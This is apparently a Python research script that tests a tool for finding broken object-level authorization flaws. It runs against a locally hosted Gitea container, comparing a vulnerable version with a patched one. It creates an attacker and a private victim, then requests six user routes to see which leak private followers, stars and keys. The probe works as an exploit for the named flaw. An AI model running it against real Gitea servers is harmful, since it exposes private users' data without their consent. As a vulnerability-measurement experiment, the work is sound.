#!/usr/bin/env python3
"""
run_gitea.py  -  Extension E, real-API check on Gitea (CVE-2026-97859).

WHAT THIS DOES
  Gitea has a known broken object level authorization flaw: seven API routes
  under /api/v1/users/{username} were registered without the visibility check,
  so an authenticated but unrelated user could read a PRIVATE user's social
  graph, stars, subscriptions and public keys. Versions <= 1.27.2 are affected;
  1.27.3 fixed it. We measure the six single-parameter read routes (the seventh,
  following/{target}, takes two ids and is out of scope here).

  The script runs ENTIRELY against a Gitea container on 127.0.0.1 that you
  started yourself. It:
    1. uses the admin account to create an attacker and a PRIVATE victim, makes
       the victim follow the admin and star a repo (so the leaked lists are not
       empty), and mints a token for the attacker,
    2. downloads the live Swagger 2.0 specification from /swagger.v1.json,
    3. for the complete spec and five degraded copies (degrade_spec.py, the same
       code as the main experiment), and with id collection off and on, decides
       what to try using the SAME rule as tester/bola_tester.py and requests each
       of the six routes as the attacker,
    4. records, per (variant, harvest), how many of the six routes leaked
       (recall out of 6) to results/real_api/gitea_results.csv.

  Ground truth: on 1.27.2 a private user's routes answer 200 to the unrelated
  attacker (the leak); on 1.27.3 they answer 404. So a 200 is a confirmed leak.

PREREQUISITES
  Start Gitea and create an admin (two commands):
    docker run -d --name gitea-vuln -p 127.0.0.1:3000:3000 \
      -e GITEA__security__INSTALL_LOCK=true -e GITEA__database__DB_TYPE=sqlite3 \
      gitea/gitea:1.27.2
    # wait ~20s for it to boot, then:
    docker exec -u git gitea-vuln gitea admin user create \
      --username adminx --password "Admin12345!" --email admin@ext.local \
      --admin --must-change-password=false

USAGE (run from the repository root)
  python experiment/real_api/run_gitea.py --version 1.27.2
  # then replace the container with gitea/gitea:1.27.3 (same steps) and:
  python experiment/real_api/run_gitea.py --version 1.27.3

  Only use this tester on systems you own or have written permission to test.
"""

import argparse
import copy
import csv
import os
import re
import sys

try:
    import requests
    from requests.auth import HTTPBasicAuth
except ImportError:
    sys.exit("Please install requests:  pip install requests")

HERE = os.path.dirname(os.path.abspath(__file__))
EXPERIMENT_DIR = os.path.dirname(HERE)
REPO_ROOT = os.path.dirname(EXPERIMENT_DIR)
sys.path.insert(0, EXPERIMENT_DIR)
sys.path.insert(0, os.path.join(REPO_ROOT, "tester"))

import degrade_spec                                       # noqa: E402
from bola_tester import _id_param, _fill, GUESS_MAX, BLIND_GUESS_MAX  # noqa: E402

VARIANTS = ("complete", "examples", "schema", "security", "parameters", "endpoint")

# The six affected single-parameter read routes (spec keys are relative to the
# Swagger basePath, usually /api/v1). We match these suffixes in the live spec.
ROUTE_SUFFIXES = ("/users/{username}/followers",
                  "/users/{username}/following",
                  "/users/{username}/starred",
                  "/users/{username}/subscriptions",
                  "/users/{username}/keys",
                  "/users/{username}/gpg_keys")

ADMIN = ("adminx", "Admin12345!")
ATTACKER = ("attacker_e", "AttackerPass123!", "attacker_e@ext.local")
VICTIM = ("victim_e", "VictimPass123!", "victim_e@ext.local")
REPO_NAME = "ext-e-repo"


# --------------------------------------------------------------------------
# Provisioning via Gitea's admin API (basic auth).
# --------------------------------------------------------------------------
def _admin_auth():
    return HTTPBasicAuth(*ADMIN)


def _create_user(base, username, password, email):
    r = requests.post(f"{base}/api/v1/admin/users",
                      json={"username": username, "password": password,
                            "email": email, "must_change_password": False},
                      auth=_admin_auth(), timeout=20)
    if r.status_code not in (201, 200) and "user already exists" not in r.text.lower():
        print(f"    note: create {username} -> {r.status_code} {r.text[:200]}")


def _set_private(base, username):
    r = requests.patch(f"{base}/api/v1/admin/users/{username}",
                       json={"login_name": username, "source_id": 0,
                             "visibility": "private"},
                       auth=_admin_auth(), timeout=20)
    if r.status_code not in (200, 201):
        print(f"    note: set {username} private -> {r.status_code} {r.text[:200]}")


def _basic(username, password):
    return HTTPBasicAuth(username, password)


def _seed_victim_data(base):
    # admin makes a public repo for the victim to star
    requests.post(f"{base}/api/v1/user/repos",
                  json={"name": REPO_NAME, "private": False, "auto_init": True},
                  auth=_admin_auth(), timeout=20)
    v_auth = _basic(VICTIM[0], VICTIM[1])
    # victim follows the admin (populates following/followers graphs)
    requests.put(f"{base}/api/v1/user/following/{ADMIN[0]}", auth=v_auth, timeout=20)
    # victim stars the admin's repo (populates starred)
    requests.put(f"{base}/api/v1/user/starred/{ADMIN[0]}/{REPO_NAME}",
                 auth=v_auth, timeout=20)


def _attacker_token(base):
    # mint a token for the attacker using the attacker's own basic auth
    r = requests.post(f"{base}/api/v1/users/{ATTACKER[0]}/tokens",
                      json={"name": "ext-e-tok", "scopes": ["read:user"]},
                      auth=_basic(ATTACKER[0], ATTACKER[1]), timeout=20)
    r.raise_for_status()
    return r.json()["sha1"]


def provision(base):
    print("  [provision] create attacker and private victim")
    _create_user(base, *ATTACKER)
    _create_user(base, *VICTIM)
    _set_private(base, VICTIM[0])
    print("  [provision] seed victim data (follow admin, star repo)")
    _seed_victim_data(base)
    token = _attacker_token(base)
    print(f"  [provision] attacker token minted ({token[:8]}...)")
    return token


# --------------------------------------------------------------------------
# Spec handling.
# --------------------------------------------------------------------------
def fetch_spec(base):
    r = requests.get(f"{base}/swagger.v1.json", timeout=20)
    r.raise_for_status()
    return r.json()


def discover_routes(spec):
    """Return {suffix: spec_path_key} for the affected routes present in the
    live spec, and the basePath. Swagger 2.0 keys are relative to basePath."""
    base_path = spec.get("basePath", "") or ""
    found = {}
    for key in spec.get("paths", {}):
        for suf in ROUTE_SUFFIXES:
            if key == suf or key.endswith(suf):
                if "get" in spec["paths"][key]:
                    found[suf] = key
    return base_path, found


def make_variant(full_spec, variant, path_key):
    spec = copy.deepcopy(full_spec)
    if variant == "complete" or path_key not in spec.get("paths", {}):
        return spec
    degrade_spec._apply_dimension(spec, path_key, variant)
    return spec


def _param_type_example(param):
    """Read the id's type and example from either OpenAPI 3 (schema.type) or
    Swagger 2.0 (type directly on the parameter)."""
    schema = param.get("schema") or {}
    t = param.get("type") or schema.get("type")
    ex = param.get("example")
    if ex is None:
        ex = param.get("x-example")
    if ex is None:
        ex = schema.get("example")
    return t, ex


def decide_candidates(spec, path_key, harvested):
    """Identical ladder to bola_tester.test_endpoint, with Swagger 2.0 aware
    type/example reading. own_id is None (ids are strings), so integer branches
    do not fire for a string id."""
    paths = spec.get("paths", {})
    if path_key not in paths or "get" not in paths[path_key]:
        return [], "endpoint_absent", None
    op = paths[path_key]["get"]
    param = _id_param(op)
    in_path = re.search(r"\{([^}]+)\}", path_key)
    if param is not None:
        name = param.get("name", "username")
        declared_type, example = _param_type_example(param)
    else:
        name = in_path.group(1)
        declared_type, example = None, None
    if example is not None:
        return [example], "example", name
    if harvested is not None:
        return [harvested], "harvested", name
    if declared_type == "integer":
        return list(range(1, GUESS_MAX + 1)), "typed_guess", name
    if declared_type is None:
        return list(range(1, BLIND_GUESS_MAX + 1)), "blind_guess", name
    return [], "no_strategy", name


def attempt(base, base_path, path_key, name, token, candidates):
    """A leak is a 200 reply to the unrelated attacker for a PRIVATE user; the
    patched version answers 404. Returns (detected, status)."""
    headers = {"Authorization": f"token {token}"}
    status = None
    for cid in candidates:
        rel = _fill(path_key, name, cid)
        url = base + (base_path if not rel.startswith(base_path) else "") + rel
        r = requests.get(url, headers=headers, timeout=20)
        status = r.status_code
        if r.status_code == 200:
            return True, status
    return False, status


def run(base, version, out_path):
    token = provision(base)
    full_spec = fetch_spec(base)
    base_path, routes = discover_routes(full_spec)
    print(f"  [spec] basePath={base_path!r}; affected routes found: {len(routes)}/6")
    for suf, key in routes.items():
        print(f"         {suf}  ->  {key}")
    if not routes:
        sys.exit("No affected routes found in the live spec. Paste the output above.")

    rows = []
    for variant in VARIANTS:
        for harvest in (0, 1):
            harvested = VICTIM[0] if harvest else None
            detected_count = 0
            strat_seen = set()
            per_route = []
            for suf, key in routes.items():
                spec = make_variant(full_spec, variant, key)
                candidates, strategy, name = decide_candidates(spec, key, harvested)
                strat_seen.add(strategy)
                if candidates:
                    det, status = attempt(base, base_path, key, name, token, candidates)
                else:
                    det, status = False, None
                detected_count += int(det)
                per_route.append(f"{suf.split('/')[-1]}={status if status is not None else '-'}")
            strategy = "/".join(sorted(strat_seen))
            rows.append({"app": "gitea", "version": version, "variant": variant,
                         "harvest": harvest, "strategy": strategy,
                         "routes_total": len(routes), "detected_count": detected_count})
            print(f"    {variant:11} harvest={harvest}  {strategy:14} "
                  f"recall={detected_count}/{len(routes)}   [{' '.join(per_route)}]")

    _write_csv(out_path, rows)
    print(f"\n  wrote {len(rows)} rows to {out_path}")


def _write_csv(out_path, rows):
    os.makedirs(os.path.dirname(out_path), exist_ok=True)
    fields = ["app", "version", "variant", "harvest", "strategy",
              "routes_total", "detected_count"]
    existing = []
    if os.path.exists(out_path):
        with open(out_path, newline="", encoding="utf-8") as f:
            existing = [r for r in csv.DictReader(f)
                        if r.get("version") != rows[0]["version"]]
    with open(out_path, "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=fields)
        w.writeheader()
        for r in existing:
            w.writerow(r)
        for r in rows:
            w.writerow(r)


def main():
    ap = argparse.ArgumentParser(description="Extension E real-API check on Gitea.")
    ap.add_argument("--version", required=True, help='label for the CSV, e.g. "1.27.2"')
    ap.add_argument("--base-url", default="http://127.0.0.1:3000")
    ap.add_argument("--out", default=os.path.join(REPO_ROOT, "results",
                                                  "real_api", "gitea_results.csv"))
    args = ap.parse_args()
    print(f"Gitea Extension E check, version label {args.version}, {args.base_url}")
    run(args.base_url, args.version, args.out)


if __name__ == "__main__":
    main()
